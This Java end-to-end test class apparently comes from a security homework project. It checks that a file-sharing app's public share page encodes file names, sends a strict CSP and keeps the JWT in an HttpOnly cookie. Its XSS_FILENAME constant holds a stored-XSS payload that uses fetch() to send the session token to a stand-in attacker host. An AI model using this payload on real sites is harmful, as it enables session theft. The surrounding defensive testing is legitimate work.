package org.example.secshare.security;

import org.example.secshare.e2e.AbstractE2ETest;
import org.junit.jupiter.api.Test;
import org.springframework.core.io.ByteArrayResource;
import org.springframework.http.HttpEntity;
import org.springframework.http.HttpHeaders;
import org.springframework.http.HttpMethod;
import org.springframework.http.HttpStatus;
import org.springframework.http.MediaType;
import org.springframework.http.ResponseEntity;
import org.springframework.util.LinkedMultiValueMap;
import org.springframework.util.MultiValueMap;

import java.nio.charset.StandardCharsets;
import java.util.Map;

import static org.assertj.core.api.Assertions.assertThat;

/**
 * HW2 — Cross-Site Scripting (stored XSS) and output handling.
 *
 * <p>Exploit coverage for the server-rendered public share page ({@code GET /s/<token>}). A file's
 * name is attacker-controlled (upload only validates the extension), stored, and later rendered to
 * whoever opens the share link. At tag {@code hw2-vulnerable} the file name is concatenated straight
 * into the HTML, so an {@code <img onerror>} payload in the name executes in the victim's browser on
 * the SecShare origin and can read the JWT the SPA keeps in {@code localStorage}. At tag
 * {@code hw2-fixed} the name is HTML-encoded (context-aware output encoding), the page carries a
 * strict Content-Security-Policy, and the JWT is issued in an {@code HttpOnly}/{@code SameSite}
 * cookie so script can neither execute nor steal the session.
 *
 * <p>All three tests assert the <em>safe</em> behaviour (A6 recommended pattern): they FAIL at
 * {@code hw2-vulnerable} and PASS at {@code hw2-fixed}.
 *
 * <p>Run: {@code ./mvnw test -Dtest=Hw2StoredXssE2ETest}
 */
class Hw2StoredXssE2ETest extends AbstractE2ETest {

    /**
     * A file name that ends in an allowed extension (so the upload is accepted) but whose body is
     * an HTML injection. If the share page renders the name without encoding, this image tag's
     * {@code onerror} runs attacker JavaScript on the SecShare origin.
     */
    private static final String XSS_FILENAME =
            "<img src=x onerror=\"fetch('https://evil.example/c?t='+localStorage.getItem('secshare_token'))\">.txt";

    /** The raw, still-executable substring. Present verbatim only when encoding is missing. */
    private static final String RAW_INJECTION = "<img src=x onerror=";

    private String uploadFile(String token, String filename, byte[] content) {
        HttpHeaders headers = new HttpHeaders();
        headers.setBearerAuth(token);
        headers.setContentType(MediaType.MULTIPART_FORM_DATA);
        ByteArrayResource filePart = new ByteArrayResource(content) {
            @Override
            public String getFilename() {
                return filename;
            }
        };
        MultiValueMap<String, Object> body = new LinkedMultiValueMap<>();
        body.add("file", filePart);
        ResponseEntity<Map> resp = rest.postForEntity(
                url("/api/files/upload"), new HttpEntity<>(body, headers), Map.class);
        assertThat(resp.getStatusCode()).isEqualTo(HttpStatus.OK);
        return (String) resp.getBody().get("id");
    }

    /** Creates a public LINK share and returns its token (parsed from the {@code /s/<token>} url). */
    private String createLinkShare(String token, String fileId) {
        ResponseEntity<Map> resp = rest.postForEntity(
                url("/api/files/" + fileId + "/shares"),
                jsonEntity("{\"type\":\"LINK\"}", token), Map.class);
        assertThat(resp.getStatusCode()).isEqualTo(HttpStatus.OK);
        String shareUrl = (String) resp.getBody().get("url");
        assertThat(shareUrl).contains("/s/");
        return shareUrl.substring(shareUrl.indexOf("/s/") + 3);
    }

    private ResponseEntity<String> getSharePage(String shareToken) {
        return rest.exchange(url("/s/" + shareToken), HttpMethod.GET,
                new HttpEntity<>(new HttpHeaders()), String.class);
    }

    @Test
    void stored_xss_in_filename_is_encoded_and_page_sends_csp() {
        // Attacker: an ordinary user who uploads a file whose NAME is an HTML injection.
        String attacker = registerAndLogin(uniqueEmail(), "attacker-password-1");
        String fileId = uploadFile(attacker, XSS_FILENAME, "payload".getBytes(StandardCharsets.UTF_8));
        String shareToken = createLinkShare(attacker, fileId);

        // Victim: opens the public link. This is the request a victim's browser makes.
        ResponseEntity<String> page = getSharePage(shareToken);
        String body = page.getBody() == null ? "" : page.getBody();

        assertThat(page.getStatusCode()).isEqualTo(HttpStatus.OK);

        // SAFE behaviour 1 — output encoding: the executable tag must never appear raw in the HTML.
        // At hw2-vulnerable the name is concatenated unescaped and this FAILS.
        assertThat(body)
                .as("share page must not reflect the file name as an executable <img onerror> tag")
                .doesNotContain(RAW_INJECTION);

        // SAFE behaviour 2 — defense in depth: a strict CSP must forbid inline/injected script.
        String csp = page.getHeaders().getFirst("Content-Security-Policy");
        assertThat(csp)
                .as("share page must send a Content-Security-Policy restricting scripts to 'self'")
                .isNotNull();
        assertThat(csp).contains("script-src 'self'");
    }

    @Test
    void jwt_is_issued_in_an_httponly_samesite_cookie() {
        String email = uniqueEmail();
        String creds = "{\"email\":\"" + email + "\",\"password\":\"cookie-password-1\"}";
        rest.postForEntity(url("/api/auth/register"), jsonEntity(creds), Void.class);

        ResponseEntity<Map> login = rest.postForEntity(url("/api/auth/login"), jsonEntity(creds), Map.class);
        assertThat(login.getStatusCode()).isEqualTo(HttpStatus.OK);

        String setCookie = login.getHeaders().getFirst(HttpHeaders.SET_COOKIE);

        // SAFE behaviour — the session token must not be reachable by JavaScript. At hw2-vulnerable
        // there is no auth cookie (the token lives in localStorage), so this FAILS.
        assertThat(setCookie)
                .as("login must set the JWT in an auth cookie")
                .isNotNull();
        assertThat(setCookie).contains("access_token");
        assertThat(setCookie.toLowerCase()).contains("httponly");
        assertThat(setCookie.toLowerCase()).contains("samesite");

        // And the cookie must actually authenticate: sending it back (as a browser would) reaches
        // a protected endpoint. This proves the defense is functional, not just a header.
        HttpHeaders withCookie = new HttpHeaders();
        withCookie.add(HttpHeaders.COOKIE, setCookie.split(";", 2)[0]);
        ResponseEntity<Map> me = rest.exchange(
                url("/api/auth/me"), HttpMethod.GET, new HttpEntity<>(withCookie), Map.class);
        assertThat(me.getStatusCode()).isEqualTo(HttpStatus.OK);
        assertThat(me.getBody()).containsEntry("email", email);
    }

    @Test
    void benign_share_page_still_shows_the_real_filename() {
        String owner = registerAndLogin(uniqueEmail(), "owner-password-1");
        String fileId = uploadFile(owner, "quarterly-report.txt", "report".getBytes(StandardCharsets.UTF_8));
        String shareToken = createLinkShare(owner, fileId);

        ResponseEntity<String> page = getSharePage(shareToken);

        assertThat(page.getStatusCode()).isEqualTo(HttpStatus.OK);
        assertThat(page.getBody())
                .as("the real feature must still render an ordinary file name")
                .contains("quarterly-report.txt");
    }
}
